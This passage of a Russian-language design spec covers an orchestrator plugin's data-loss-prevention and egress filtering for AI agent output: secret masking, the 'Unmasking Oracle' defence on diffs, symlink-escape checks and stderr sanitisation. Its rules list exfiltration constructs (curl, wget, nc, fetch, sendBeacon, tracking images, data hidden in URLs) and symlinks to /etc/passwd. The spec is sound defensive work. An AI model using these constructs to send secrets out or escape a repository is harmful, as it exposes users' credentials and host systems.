Маскирование секретов (ранее в r33) заменяется единым движком со стандартизированными ASCII-псевдонимами. Замены выполняются детерминированно с ведением локальной таблицы соответствий задачи (`DLP_MAP`):

| Тип данных | Формат ASCII-замены | Источник сущностей | Обратимость (Unmasking) |
|---|---|---|---|
| **Сетевые имена и домены** | `host-${N}.bb-mask.internal` | Сканер сетевых адресов и хостов, `BB_SERVER_URL` | Двусторонняя (по словарю задачи) |
| **IPv4-адреса** | `198.51.100.${N}` (RFC 5737 TEST-NET-2) | IP-сканер (IPv4 regex) | Двусторонняя (по словарю задачи) |
| **ID тредов и задач** | `thr_MASKED_${NNN}`, `TASK_MASKED_${NNN}` | Реестр активных ID тредов и задач | Двусторонняя (по словарю задачи) |
| **Секреты, ключи API, токены** | `__BB_REDACTED_SECRET_${NNN}__` | Шаблоны `leaks` (§22.1), `confidentialPaths`, ключи провайдеров, in-place `.npmrc` | **Строго односторонняя** |

### 4.2. Алгоритм защиты от Unmasking Oracle

```
[Выходной unified diff от публичной модели]
                  │
                  ▼
   ┌──────────────────────────────┐
   │ Построчный синтаксический    │
   │ разбор unified diff          │
   └──────────────┬───────────────┘
                  │
        ┌─────────┴─────────┐
        ▼                   ▼
[Строки контекста ' '    [Строки добавлений '+']
 и удаления '-']                    │
        │                           ▼
        │               Содержит ли токен секрета
        │               __BB_REDACTED_SECRET_*__?
        │                    │              │
        │                   ДА             НЕТ
        │                    │              │
        │                    ▼              ▼
        │           ОТКАЗ СДАЧИ        Разрешена замена
        │           dlp-violation      только хостов и IP
        │                                   │
        ▼                                   ▼
Разрешена обратная               [Контролируемый патч]
подстановка секрета                         │
для сходимости git apply                    ▼
        │                        Применение git apply
        └─────────────┬─────────────────────┘
                      │
                      ▼
        ┌───────────────────────────┐
        │  Вторичный DLP-скан       │
        │  результирующего коммита  │
        └─────────────┬─────────────┘
                      │
            Прошёл проверку?
              │            │
             ДА           НЕТ ──► ОТКАЗ: коммит блокирован
              ▼
    Успешная фиксация
```

**Нормативные правила демаскирования:**
1. Обратная подстановка токена секрета `__BB_REDACTED_SECRET_NNN__` разрешена **СТРОГО в неизменённых контекстных строках `' '` и удаляемых строках `'-'`** unified diff. Это обеспечивает сходимость `git apply` на реальном репозитории при изменении существующих строк.
2. Если токен секрета `__BB_REDACTED_SECRET_NNN__` обнаружен в строке добавления (`'+'`) диффа ЛИБО в теле отчёта / комментария исполнителя, операция сдачи **немедленно бракуется** с отказом:
   `dlp-violation: token exfiltration detected in diff addition or report body`.
   Никакого скрытого запекания реального секрета в репозиторий не допускается.

### 4.3. Валидация символических ссылок (Symlink Traversal Protection)

При разборе `patch.diff` (до применения к доверенному рабочему дереву) оркестратор анализирует патч на предмет создания или модификации символических ссылок (`new file mode 120000`):
1. **Запрет абсолютных симлинков:** если целевой путь (target) симлинка начинается с `/` (например `+ /etc/passwd` или `+ /home/ubuntu/.bb/config.json`), патч немедленно отклоняется с ошибкой:
   `symlink-violation: absolute symlink target '<target>' is prohibited`.
2. **Запрет выхода за пределы репозитория:** если относительный путь симлинка с учётом переходов `../` выходит за пределы корня репозитория (`path.resolve(repoRoot, linkDir, target)` лежит вне `repoRoot`), патч отклоняется:
   `symlink-violation: symlink target '<target>' escapes repository root`.
3. **Проверка путей перед применением:** до вызова `git apply` оркестратор проверяет каждый затрагиваемый в `patch.diff` путь в рабочем дереве: если целевой файл на хосте уже является существующей символической ссылкой, наложение патча отклоняется (`symlink-violation: cannot patch through existing symlink on host`), защищая хост от побега через предсуществующие симлинки.

---

### 4.4. Egress-фильтр исходящего ответа (Outbound Egress Filter)

**Позиция в конвейере:** полный ответ агента на маршруте `trust != "trusted-local"` — тело отчёта, комментарии, блоки кода вне патча, а также `patch.diff` — проходит детерминированный Egress-фильтр **ДО рендера в UI и ДО записи артефактов и применения диффа**. Отклонённый отказом ответ не отображается и не записывается ни в какой форме (Fail-Closed).

**Порядок относительно §4.2:** синтаксический разбор ответа → проверка токенов секретов в `'+'`-строках и теле отчёта (`dlp-violation`, §4.2) → контролируемое демаскирование §4.2 (хосты/IP — в `'+'`-строках, секреты — только в `' '`/`'-'`) → **Egress-скан уже демаскированного содержимого** → `git apply`. Прогон фильтра строго после демаскирования обязателен: маска `host-N.bb-mask.internal` или `198.51.100.N` в URL разворачивается в реальный адрес до проверки — иначе фильтр пропускал бы внешний хост, скрытый за маской (утечка/SSRF). Обратимые маски (`host-N.bb-mask.internal`, `198.51.100.N`, `thr_MASKED_*`, `TASK_MASKED_*`) демаскируются по словарю задачи также в теле отчёта и комментариях до egress-скана — URL в тексте проверяется как реальный адрес; токены секретов `__BB_REDACTED_SECRET_*__` в теле отчёта не демаскируются — их наличие там уже `dlp-violation` (§4.2, п. 2). При отказе `egress-violation` применение патча не выполняется.

**Область нейтрализации:** замена URL плейсхолдером (Класс 1) применяется **СТРОГО к тексту ответа** — отчёту, комментариям и сообщениям, отображаемым в UI и записываемым в артефакты задачи. В `patch.diff` нейтрализация **запрещена**: молчаливая подмена запекала бы синтетический плейсхолдер в доверенный репозиторий (пиксель-трекер в `README.md` прошёл бы вместо браковки) и портила легитимные ссылки без ведома автора. Строгий отказ сдачи `egress-violation: egress construct in patch addition` (по аналогии с `dlp-violation` §4.2 и `symlink-violation` §4.3) выносится при обнаружении в добавляемой строке `'+'`:
   - автозагружаемой конструкции Класса 1 (п. 1) либо URL с запрещённой схемой (п. 3) — в любом файле;
   - внешние гиперссылки/кликабельные каналы Класса 1 (п. 2) вне allowlist — **только** в файлах единого списка браузерно-рендеримых документов (`*.md`, `*.markdown`, `*.mdx`, `*.html`, `*.htm`, `*.rst`, `*.adoc`, `*.svg`), и **только** на маршруте `trust: "public"`: любая кликабельная внешняя ссылка (`[текст](url)`, `<a href>`, `<a xlink:href>`, `<area href>`, `<form action>`) в опубликованном документе способна нести данные наружу через path, userinfo, subdomain, query или fragment, тогда как строковый URL в исходном коде и на доверенных маршрутах не инициирует запрос при записи или просмотре источника.
   - активный HTML/SVG (`<script>`, `on*`-обработчики, `<svg>` с `<script>`/`on*`/`<foreignObject>`) в браузерно-рендеримых документах (`*.md`, `*.markdown`, `*.mdx`, `*.html`, `*.htm`, `*.rst`, `*.adoc`, `*.svg`) — строгий отказ `egress-violation`.
   - **Пост-образ рендеримых документов и многострочные конструкции:** для каждого изменяемого/добавляемого рендеримого документа фильтр строит полный post-image в памяти (из исходного файла `readOriginalFile` + применённого патча) и сравнивает активные egress-конструкции в `post-image` с `pre-image` с помощью канонического HTML/SVG/Markdown-разбора: активация ранее закомментированного ресурса (например, удаление `<!--` и `-->` вокруг `<img>`) или многострочный тег/атрибут с переносами LF (`<img\nsrc="ht\ntps://...">`) немедленно дают `egress-violation`. Для не-рендеримых файлов проверяются склеенные блоки добавляемых `'+'`-строк каждого hunk (закрывая многострочные автозагружаемые конструкции).

   **Класс 2 к `patch.diff` не применяется:** `fetch`, `XMLHttpRequest`, `sendBeacon`, `EventSource`, `WebSocket`, `import()`, `curl`, `wget`, `nc` в `'+'`-строках — легитимный сетевой код (API-клиенты, провайдеры, тесты); их блокировка сделала бы невозможной любую правку сетевого кода на `trusted-cloud`/`public`. Строки `' '` и `'-'` патча не проверяются и не модифицируются: контекст соответствует существующему содержимому репозитория, удаляемые строки не вносят новых конструкций — так сохраняется сходимость `git apply` (по аналогии с §4.2).

**Класс 1 — нейтрализация автозагружаемых ресурсов и ссылок с данными (текст ответа):**

Следующие конструкции не отклоняют ответ целиком: в них внешний URL заменяется плейсхолдером `__BB_EGRESS_BLOCKED_URL_${NNN}__` (детерминированная нумерация в пределах ответа), а хост назначения фиксируется в журнале:

1. Автозагружаемые конструкции с URL на внешний хост (`http://`, `https://`, протокол-относительный `//`):
   - Markdown-изображения: inline-форма `![alt](url)` и reference-формы `![alt][id]`, `![alt][]`, `![id]` (shortcut reference CommonMark), включая само определение `[id]: url "title"`, если оно используется изображением;
   - HTML/MDX-элементы: `<img>`, `<source>`, `<video>`, `<audio>`, `<track>`, `<iframe>`, `<object>`, `<embed>`, `<link>`, `<script src>`/`href`, `<input src>`, `<meta http-equiv="refresh">` (автопереадресация), `<base href>` — сам по себе запроса не делает, но переопределяет разрешение всех относительных URL документа, и связка `<base href="https://внешний-хост/">` + относительный `src` обходит allowlist относительных URL; SVG-элементы `<image>`, `<use>`, `<feImage>`;
   - автозагрузочные атрибуты: `src`, `srcset`, `poster`, `background`, `href`/`xlink:href` в перечисленных элементах, `data` у `<object>`, `codebase`, `formaction`, legacy `dynsrc`/`lowsrc`; атрибут `ping` у `<a>`/`<area>` (фоновый beacon-запрос по клику);
   - CSS: `url()` и `@import` (в `<style>`, атрибутах `style` и подключаемых стилях), включая `background(-image)`, `list-style-image`, `cursor`, `content`, `@font-face src`.
2. Внешние гиперссылки и кликабельные каналы: Markdown-ссылки `[текст](url)` (inline и reference-форма `[id]: url`), автоссылки (`<https://…>`, голый `https://…`, `//host/…`, а также схема без слэшей вида `https:host/path`, нормализуемая WHATWG во внешний URL), HTML/SVG-ссылки `<a href>`, `<a xlink:href>`, `<area href>` и HTML-формы `<form action=...>`, чей канонический WHATWG `hostname` не входит в allowlist (`localhost`, `127.0.0.0/8`, `[::1]` и явно заданный владельцем список `allowedDomains`, по умолчанию пустой `[]`) — **независимо от того, где расположены данные** (в path `/collect/<данные>`, userinfo `https://<данные>@host/`, поддомене `<данные>.host`, query или fragment). Наличие `userinfo` в URL всегда запрещено даже для доменов из `allowedDomains`. Текст ссылки сохраняется, URL заменяется плейсхолдером; для reference-формы нейтрализуется URL в определении ссылки.
3. URL со схемами, отличными от `http`/`https` (`file:`, `javascript:`, `vbscript:`, `ftp:`, `data:` вне разрешённого подкласса allowlist и прочие), нейтрализуются плейсхолдером независимо от наличия параметров.
4. Активный HTML/SVG без явного внешнего URL: inline `<script>...</script>`, любые HTML/SVG event-handler атрибуты `on*` (`onload`, `onerror`, `onclick`, `onfocus`, `onmouseover`, `onanimationstart` и т.д. — на любых тегах, включая `<img>` с разрешённым `data:image/png;base64`), исполняемый `<svg>` (содержащий `<script>`, `on*`, `<foreignObject>`, `<animate>`, `<set>`) и `<iframe srcdoc=...>` — в тексте ответа и комментариях нейтрализуются fail-closed с записью `EgressSecurityEvent`.

**Класс 2 — строгий отказ (active egress, тело ответа вне диффа):**

Обнаружение **строго в теле ответа вне `patch.diff`** активных сетевых вызовов и JavaScript-навигации — `fetch(`, `XMLHttpRequest`, `navigator.sendBeacon`, `EventSource(`, `WebSocket(`, динамический `import(` по внешнему URL, `window.open(`, `location =` / `location.href` / `location.assign(` / `location.replace(` / `document.location`, а также `curl`, `wget`, `nc` с внешним адресом в блоках кода — трактуется как активная попытка эксфильтрации. Сдача немедленно бракуется с отказом:
`egress-violation: active outbound request detected in response body`.
Ответ не отображается и не записывается; причина, класс конструкции и хост назначения регистрируются в журнале как security-событие. К `patch.diff` Класс 2 не применяется (см. «Область нейтрализации»): те же вызовы в `'+'`-строках — обычный сетевой код и egress-нарушением не являются (DLP- и symlink-проверки §4.2/§4.3 при этом действуют).

**Allowlist (проходит без изменений):**
- loopback-адреса `localhost`, `127.0.0.0/8`, `[::1]` (без `userinfo`);
- явно заданные владельцем доверенные домены `allowedDomains?: string[]` (по умолчанию пуст `[]`, точное совпадение `hostname` по WHATWG, без `userinfo` и только для гиперссылок — не открывает автозагружаемые `<img>`/`<iframe>`/`<script>` без отдельного разрешения);
- относительные URL (`path`, `./path`, `../path`, `/path`), якоря `#…` и ссылки внутри документа — **за исключением протокол-относительных `//host/path`**, которые относительными не считаются и проверяются как внешние (Класс 1, п. 1);
- `data:`-URL — **СТРОГО растровые** `data:image/png`, `data:image/jpeg`, `data:image/gif`, `data:image/webp` (в т.ч. с `;base64`) и **только в контекстах изображений** (`![…](…)`, `<img src>`/`srcset`, `poster`, CSS `url()` изображений). Любой иной MIME (`data:text/html`, `data:image/svg+xml`, `data:application/*` и т.д.) и растровый `data:` вне контекста изображения — нейтрализация в тексте ответа / `egress-violation` в патче: SVG и HTML внутри `data:` способны нести скрипты и внешние ссылки.

Маски DLP (`host-N.bb-mask.internal`, `198.51.100.N`, `__BB_REDACTED_SECRET_*__`, `thr_MASKED_*`, `TASK_MASKED_*`) в URL-allowlist **не входят**: egress-скан выполняется после демаскирования §4.2, и замаскированные хосты проверяются уже как реальные адреса. Токены секретов и маски ID тредов/задач не являются хостами: секрет-токен в отчёте или `'+'`-строке — `dlp-violation` (§4.2); маски `thr_MASKED_*`/`TASK_MASKED_*` внутри URL трактуются как обычные данные query/fragment.

**Журналирование:** каждая нейтрализация и каждый отказ регистрируются security-событием с полями: `timestamp`, `taskKey`, `route`, класс конструкции, хост назначения; полный URL после демаскирования целиком сохраняется в журнале задачи для форензики (журнал — локальное доверенное хранилище, исходящий запрос при этом не выполняется).
### 4.5. Санитизация stderr, консольного вывода и топологии хоста (Вектор 6)

Поток стандартного вывода ошибок (stderr) процессов внутри Snapshot Sandbox, диагностические сообщения утилит и внутренние ошибки рантайма хоста на публичных маршрутах (`trust: public`) несут риск раскрытия топологии хоста (структура каталогов пользователя, пути к системным библиотекам и бинарникам, токены в сообщениях об ошибках, стектрейсы Node.js/Bun).

Для маршрутов с уровнем доверия `trust: public` оркестратор применяет полный обязательный конвейер санитизации stderr и сообщений об ошибках (а системная egress-нейтрализация внешних URL/HTML и инертное plain-text экранирование stderr обязательны для **всех** маршрутов `trust != "trusted-local"`, включая `trusted-cloud`, в соответствии с §4.4):

```
[Сырой поток stderr / сообщения об ошибках песочницы]
                         │
                         ▼
   ┌───────────────────────────────────────────┐
   │ 1. Обрезка и лимит длины (Chatter Budget) │  (не более 2000 символов на запуск,
   │    Отсечение внутренних стектрейсов хоста │   удаление фреймов node:internal, ~/.bb)
   └─────────────────────┬─────────────────────┘
                         │
                         ▼
   ┌───────────────────────────────────────────┐
   │ 2. Санитизация путей файловой системы     │  (/home/ubuntu/..., /tmp/bb-sandbox-...
   │    (Абсолютные пути хоста → [path] /      │   → /workspace/... или DLP-маски)
   │     относительные пути песочницы)         │
   └─────────────────────┬─────────────────────┘
                         │
                         ▼
   ┌───────────────────────────────────────────┐
   │ 3. DLP-маскирование токенов и секретов    │  (токены → __BB_REDACTED_SECRET_*__,
   │    (DLP Redaction Engine по §4.1)         │   IP → 198.51.100.*, хосты → *.bb-mask.internal)
   └─────────────────────┬─────────────────────┘
                         │
                         ▼
   ┌───────────────────────────────────────────┐
   │ 4. Гейт безопасной фиксации               │
   │    Запись в журнал events / ответ агента  │
   └───────────────────────────────────────────┘
```

**Нормативные правила санитизации:**
1. **Нормализация и маскирование путей (Path Masking):**
   - Все абсолютные пути хоста (`/home/ubuntu/...`, `/home/*`, пути временного каталога песочницы `/tmp/bb-sandbox-*`, каталоги сокетов и кэшей) заменяются на относительные виртуальные пути песочницы `/workspace/<relativePath>` либо на детерминированные ASCII-маски `[path]`.
   - Системные пути хоста (`/usr/bin/...`, `/var/...`, `/etc/...`) заменяются обобщёнными идентификаторами исполняемых файлов или масками без указания физического размещения на хосте.
2. **Маскирование секретов и сетевых адресов:**
   - Весь текст stderr перед логированием и отправкой пропускается через DLP Redaction Engine (§4.1): найденные токены API, токены приватных реестров и учетные данные заменяются односторонними масками `__BB_REDACTED_SECRET_NNN__`, IPv4-адреса хоста — `198.51.100.N`, сетевые имена — `host-N.bb-mask.internal`.
3. **Бюджет размера и отсечение стектрейсов (Chatter & Budgeting):**
   - Бюджет сохраняемого и отображаемого stderr ограничивается лимитом **2000 символов** на один запуск инструмента/коннектора (аналог чистки stderr в `provider-agy/harness-pool.mjs` и контракта `provider-bridge.ts`).
   - Внутренние строки стека выполнения хоста (`node:internal/*`, пути к плагинам `/home/ubuntu/.bb/plugins/*`, стеки вызовов рантайма) автоматически отсекаются, сохраняя только верхнеуровневую диагностическую строку ошибки (например, `Error: compilation failed` вместо многостраничного стектрейса с путями хоста).
4. **Строгий гейт фиксации (Gate before Log & Response):**
   - Санитизация выполняется **СТРОГО ДО** сохранения в персистентный журнал событий (`events`), журнал отладки оркестратора и **СТРОГО ДО** включения в тело ответа треда, комментарии задачи или UI-уведомления.
   - Запись сырого, несанитизированного stderr с публичных маршрутов в журнал событий или отправка клиенту категорически запрещена.

### 4.6. Программный контракт модулей этапа `PLUG-459`

Этап `PLUG-459` реализует автономные детерминированные модули защиты данных и исходящего трафика по §4.1–§4.5 (без изменения `ZERO_LEAK_SANDBOX_AVAILABLE = false` и без запуска `bwrap` — рантайм песочницы, префлайт Б4, слепок Б1/Б2/Б8 и манифест Б7 подключаются в `PLUG-460`):

1. **Модуль `plugins/bb-plugin-orchestrator/src/zero-leak-dlp.ts` [new]:**
   - `DlpMappingEntry`, `DlpMapSnapshot`, `DlpRedactionOptions`, `DlpRedactionEngine` [new]: детерминированная таблица соответствий задачи (`DLP_MAP`) с отдельной нумерацией для хостов (`host-${N}.bb-mask.internal`), IPv4 (`198.51.100.${N}` по RFC 5737 TEST-NET-2, причём loopback `127.0.0.0/8` и уже замаскированные `198.51.100.0/24` не перемаскируются), ID тредов/задач (`thr_MASKED_${NNN}`, `TASK_MASKED_${NNN}`) и односторонних секретов (`__BB_REDACTED_SECRET_${NNN}__`). Одинаковое исходное значение в пределах одной сессии `DlpRedactionEngine` всегда получает одну и ту же маску; для каждого секрета фиксируется множество исходных файлов (`sourceFiles: Set<string>`), в которых он встречался при маскировании; `exportMap()`/`restoreMap()` поддерживают детерминированное восстановление словаря (включая привязку `sourceFiles`) в пределах задачи.
   - `redactText(text: string, opts?: { sourceFile?: string }): string` — маскирует секреты (шаблоны `leaks` из `scan.ts` / встроенные шаблоны токенов, ключей API, приватных ключей, паролей в URL, `Authorization: Bearer …`, явные дополнительные `knownSecrets`), приватные/внутренние домены (включая `serverUrl` / `knownHosts`), IPv4-адреса, а также переданные `knownThreadIds` / `knownTaskKeys` и пути хоста (`hostPaths`). При передаче `sourceFile` регистрирует нормализованный относительный путь файла в `sourceFiles` каждого обнаруженного секрета.
   - `redactPackageManagerConfig(filename: ".npmrc" | ".yarnrc.yml" | string, content: string): string` — выполняет in-place замену токенов приватных реестров (`_authToken`, `_auth`, `_password`, `npmAuthToken`, `npmAuthIdent`, `httpProxy`/`httpsProxy` с учётными данными, inline credentials в URL реестров) на односторонние маски `__BB_REDACTED_SECRET_${NNN}__` с сохранением структуры строк и регистрацией в `DLP_MAP` с привязкой `sourceFiles` к `filename` (без удаления файла).
   - `unmaskReportText(text: string): { ok: true; text: string } | { ok: false; code: "dlp-violation"; message: string; tokens: string[] }` — проверяет **текст ответа/комментария агента**: при обнаружении любого токена секрета `__BB_REDACTED_SECRET_\d+__` возвращает отказ `dlp-violation` (`dlp-violation: token exfiltration detected in diff addition or report body`) без подстановки реального секрета; иначе демаскирует только обратимые маски (`host-N.bb-mask.internal`, `198.51.100.N`, `thr_MASKED_NNN`, `TASK_MASKED_NNN`) по `DLP_MAP`.
   - `verifySandboxPlaceholders(workTreeDir: string, placeholderRelPaths: readonly string[]): Promise<SandboxPlaceholdersResult>` (`Promise<{ ok: true } | { ok: false; code: "sandbox-placeholder-traversal"; message: string; path: string }>`, **асинхронная, результат обязательно ожидать через `await`** — §24.1 запрещает синхронные ФС-вызовы), `extractSafeGitDiffArgs(opts: { hostGitDir: string; workTreeDir: string; excludeArgs?: readonly string[]; placeholderRelPaths?: readonly string[] })` и `extractSafeGitPatch(opts: { hostGitDir: string; workTreeDir: string; excludeArgs?: readonly string[]; placeholderRelPaths?: readonly string[]; outputPath?: string }): Promise<ExtractSafeGitPatchResult>` (`Promise<{ ok: true; patch: string; outputPath?: string } | { ok: false; code: "sandbox-placeholder-traversal" | "sandbox-output-inside-worktree" | "git-extraction-failed" | "patch-too-large"; message: string; path?: string; stage?: "clean" | "add" | "diff" | "write" }>`, **асинхронная, результат обязательно ожидать через `await`**) — реализация полного безопасного pipeline извлечения патча (§3.1 шаг 4: покомпонентная асинхронная `lstat`-проверка `placeholderRelPaths` без следования по симлинкам и **без** покомпонентного host-side `rm -rf` → при обнаружении симлинка в любом промежуточном или конечном компоненте немедленный fail-closed отказ `sandbox-placeholder-traversal`; затем `clean -fdX`, `add -AN`, `diff --no-renames --no-ext-diff --no-textconv --no-color HEAD -- . ...`). **Все три** команды выполняются строго с `--git-dir=hostGitDir --work-tree=workTreeDir`, `GIT_CONFIG_NOSYSTEM=1`, `GIT_CONFIG_GLOBAL=/dev/null`, `-c core.fsmonitor=false -c core.hooksPath=/dev/null -c core.pager=cat -c diff.external= -c diff.renames=false` и обязательным исключением `:(exclude).git`, `:(exclude).git/**` и всех `placeholderRelPaths`; при передаче `outputPath` проверяется, что путь сохранения патча лежит **строго вне** `workTreeDir` (fail-closed ошибка при попытке записи внутрь writable sandbox). Агентский `$SANDBOX_DIR/.git` (включая `core.fsmonitor`, `core.hooksPath`, `diff.external`, `diff.<driver>.textconv` в его `.git/config`) не открывается и не выполняется ни одной командой pipeline.
   - `unmaskAndValidateDiff(diff: string, opts: { readOriginalFile: (relPath: string) => string | null }): { ok: true; diff: string } | { ok: false; code: "dlp-violation"; message: string; line?: number; filePath?: string; token?: string }` — строгий построчный разбор unified diff (заголовки `diff --git`/`---`/`+++`/`@@`, отдельное извлечение и корректный git-unquote `oldFilePath` и `newFilePath`, контекст `' '`, удаления `'-'`, добавления `'+'`):
     - **запрет rename/copy-патчей (включая headerless rename) и бинарных/не-unified форм:** немедленный fail-closed отказ `dlp-violation` при любом из условий: (1) заголовки `rename from`, `rename to`, `copy from`, `copy to` или `similarity index`; (2) после git-unquote `oldFilePath !== newFilePath` (кроме строго допустимых `/dev/null` для создания `oldFilePath === "/dev/null"` либо удаления `newFilePath === "/dev/null"` — полностью закрывает headerless rename вида `--- a/.npmrc` / `+++ b/docs/public.txt`); (3) бинарные или не-unified/повреждённые патчи (`GIT binary patch`, `Binary files ... differ`, `literal`/`delta`, malformed заголовки или hunk-строки без допустимого префикса); (4) наличие токена секрета `__BB_REDACTED_SECRET_\d+__` или реального секрета в самом имени/пути файла `oldFilePath`/`newFilePath`;
     - **обязательность `readOriginalFile`:** для любого диффа, затрагивающего существующие файлы (`oldFilePath !== "/dev/null"`), callback `readOriginalFile` **строго обязателен**; его отсутствие, возврат `null`, ошибка чтения или несовпадение демаскированной строки с содержимым исходного файла немедленно дают fail-closed отказ `dlp-violation` ДО материализации секрета;
     - в строках `'+'` наличие любого токена `__BB_REDACTED_SECRET_\d+__` немедленно даёт отказ `dlp-violation` (защита от Unmasking Oracle); в `'+'`-строках без токенов секретов разрешена обратная подстановка только обратимых масок (хосты, IP, ID);
     - в строках `' '` и `'-'` обратная подстановка токена секрета разрешена **ТОЛЬКО** если: (а) `oldFilePath === newFilePath` (или `newFilePath === "/dev/null"` при удалении) и этот путь входит в `sourceFiles` данного токена в `DLP_MAP` (попытка подставить токен в `' '`/`'-'` чужого файла немедленно даёт отказ `dlp-violation`), и (б) демаскированная строка реально присутствует в исходном файле `readOriginalFile(oldFilePath)` (исключая фабрикацию контекста в чужом фрагменте). Результирующий демаскированный дифф предназначен исключительно для доверенного `git apply` и не передаётся обратно внешнему провайдеру.
   - `secondaryDlpScan(stagedOrResultDiff: string, engine: DlpRedactionEngine, opts: { readPostImageFile: (relPath: string) => string | null; readOriginalFile?: (relPath: string) => string | null }): { ok: true } | { ok: false; code: "dlp-violation"; message: string; line?: number; filePath?: string; pattern?: string }` — обязательный вторичный DLP-скан результирующего диффа на `post-image` перед изменением/фиксацией (§3.2 п.2 шаг 5, §4.2, ADR-0035 §3; в `collectAndApplySandboxPatch` вызывается после `apply --check` строго до `git apply` на построенном в памяти `post-image` с передачей `{ readPostImageFile, readOriginalFile }`):
     - отклоняет rename/copy-заголовки, headerless rename (`oldFilePath !== newFilePath` вне `/dev/null`), `GIT binary patch`/не-unified формы;
     - требует **обязательный** callback `readPostImageFile` для каждого добавленного/изменённого файла (`newFilePath !== "/dev/null"`), а для каждого модифицированного существующего файла (`oldFilePath !== "/dev/null"` и `newFilePath !== "/dev/null"`) также **обязательный** callback `readOriginalFile` (для построения доверенного `expected post-image` и origin-aware проверки неизменённых строк): отсутствие требуемого callback, возврат `null` (ошибка чтения) либо расхождение `post-image` с результатом применения патча к оригиналу немедленно дают fail-closed отказ `dlp-violation`;
     - сканирует одновременно: (1) имена/пути файлов (`oldFilePath`/`newFilePath`), (2) добавляемые строки `'+'` диффа и (3) полное post-image содержимое `readPostImageFile(newFilePath)` (origin-aware: для существующего файла, который изначально легитимно содержал секрет из `sourceFiles` в неизменённой строке, новые или перенесённые вхождения секрета, все остаточные токены `__BB_REDACTED_SECRET_\d+__` и **любые неучтённые секреты** по общим шаблонам `leaks` из `scan.ts` немедленно блокируют коммит с `dlp-violation`).
   - `validatePatchSymlinks(diff: string, repoRoot: string): Promise<SymlinkValidationResult>` (`Promise<{ ok: true } | { ok: false; code: "symlink-violation"; message: string; target?: string; path?: string }>`, **асинхронная, результат обязательно ожидать через `await`** — иначе проверка §4.3 была бы пропущена на truthy `Promise`) — реализация §4.3 (проверка путей хоста **всегда обязательна**, без флага отключения): запрещает создание/изменение симлинков (`new file mode 120000` / `old mode 120000` / `new mode 120000`) с абсолютной целью (`symlink-violation: absolute symlink target '<target>' is prohibited`) либо с выходом за пределы `repoRoot` (`symlink-violation: symlink target '<target>' escapes repository root`), а также обязательно асинхронно проверяет каждый затрагиваемый патчем путь в `repoRoot` (включая все промежуточные сегменты пути) на предсуществующие символические ссылки хоста (`symlink-violation: cannot patch through existing symlink on host`).
   - `MAX_STDERR_CHARS = 2000`, `sanitizeStderr(raw: string, opts?: StderrSanitizeOptions): string` и `emitSanitizedStderr(raw: string, sinks: StderrSinks, opts?: StderrSanitizeOptions): string` — реализация §4.5 (Вектор 6) с учётом `trust?: EgressTrustLevel` (по умолчанию `"public"`, fail-closed):
     1) на `public` отсекает внутренние фреймы стектрейсов хоста (`node:internal/*`, фреймы плагинов и рантайма хоста под `/.bb/`, `node_modules/`), сохраняя диагностическую строку ошибки;
     2) на `public` нормализует пути песочницы (`/tmp/bb-sandbox-<id>/<rel>` и переданный `sandboxDir`) в `/workspace/<rel>`, а прочие абсолютные пути хоста (домашние каталоги пользователей, системные каталоги `/var/…`, `/etc/…`, `/usr/…`, каталоги сторонних пакетов и `hostPaths`) — в `[path]` (либо обобщённое имя бинарника для системных утилит);
     3) на `public` (и базовый скраббинг секретов на `trusted-cloud`) пропускает результат через DLP-маскирование (`redactText`: секреты → `__BB_REDACTED_SECRET_NNN__`, IPv4 → `198.51.100.N`, хосты → `host-N.bb-mask.internal`);
     4) **закрытие egress-канала и активного HTML через stderr для всех `trust !== "trusted-local"` (как `public`, так и `trusted-cloud`):** прогоняет очищенную строку через тот же канонический разбор URL/HTML/entities/WHATWG, что в §4.4/§4.6 (в системном режиме, который не трактует системные DLP-маски `__BB_REDACTED_SECRET_*__` как нарушение): любые внешние URL (`http://`, `https://`, `//host/...`, запрещённые схемы, entity-encoded URL, данные в path/userinfo/subdomain/query/fragment вне allowlist), HTML/Markdown автозагружаемые конструкции (`<img ...>`, `<iframe srcdoc=...>`, `![...](...)`), активный HTML/JS (inline `<script>`, любые `on*`-атрибуты, исполняемый `<svg>`, JS-навигация) нейтрализуются плейсхолдером `__BB_EGRESS_BLOCKED_URL_NNN__` / `__BB_EGRESS_BLOCKED_ACTIVE_NNN__`, после чего выполняется **обязательное инертное plain-text экранирование HTML** (`<` → `&lt;`, `>` → `&gt;`), гарантируя отсутствие autolink и исполнения HTML/событий;
     5) жёстко ограничивает итоговую длину жёстким потолком `Math.min(opts?.maxChars ?? 2000, 2000)` символов (передать лимит > 2000 невозможно; усечение не разрывает и не раскрывает секрет);
     6) `emitSanitizedStderr` прогоняет `sanitizeStderr` **строго до** передачи очищенной строки в приёмники `writeEvent`, `writeDebugLog` и `writeDiagnostic` — сырой stderr не попадает ни в журнал событий, ни в журнал отладки, ни в пользовательский вывод. Системная диагностика stderr, сформированная оркестратором, передаётся отдельным системным каналом **после** проверки агентского текста в `unmaskReportText` (не смешивается с агентским текстом и никогда не демаскируется), поэтому маски `__BB_REDACTED_SECRET_*__` в системном stderr не конфликтуют с `dlp-violation` для агентского ответа.

2. **Модуль `plugins/bb-plugin-orchestrator/src/zero-leak-egress.ts` [new]:**
   - `EgressTrustLevel = "trusted-local" | "trusted-cloud" | "public"`, `EgressSecurityEvent`, `EgressFilterInput`, `EgressFilterResult` [new].
   - `filterOutboundResponse(input: EgressFilterInput): EgressFilterResult` — детерминированный fail-closed конвейер §4.4:
     - при `trust === "trusted-local"` возвращает вход без изменений и без событий;
     - при `trust !== "trusted-local"` контекст `dlp` (`DlpRedactionEngine`) **строго обязателен**, а при наличии `patchDiff` также **строго обязателен** `readOriginalFile`: при отсутствии `dlp` немедленно возвращает fail-closed отказ `{ ok: false, code: "dlp-context-missing", sanitizedReport: null, sanitizedComments: null, sanitizedPatch: null, events: [event] }` с обязательным `EgressSecurityEvent` (`timestamp`, `taskKey`, `route`, `constructClass: "dlp-context-missing"`, `action: "rejected"`, `host: ""`, `url: ""`, `reason: "dlp-context-missing"`) без отображения и без применения патча;
     - при наличии `dlp` соблюдает обязательный порядок §4.4: (1) сначала `unmaskReportText` (для `reportText` и `comments`) и `unmaskAndValidateDiff` (для `patchDiff` с обязательным `readOriginalFile` и запретом rename/copy/headerless-rename/binary-патчей) — при `dlp-violation` немедленно возвращает fail-closed отказ `dlp-violation` (`sanitizedReport: null`, `sanitizedComments: null`, `sanitizedPatch: null`, с обязательным `EgressSecurityEvent` с `action: "rejected"`) до egress-скана; (2) затем выполняет Egress-скан уже демаскированного содержимого;
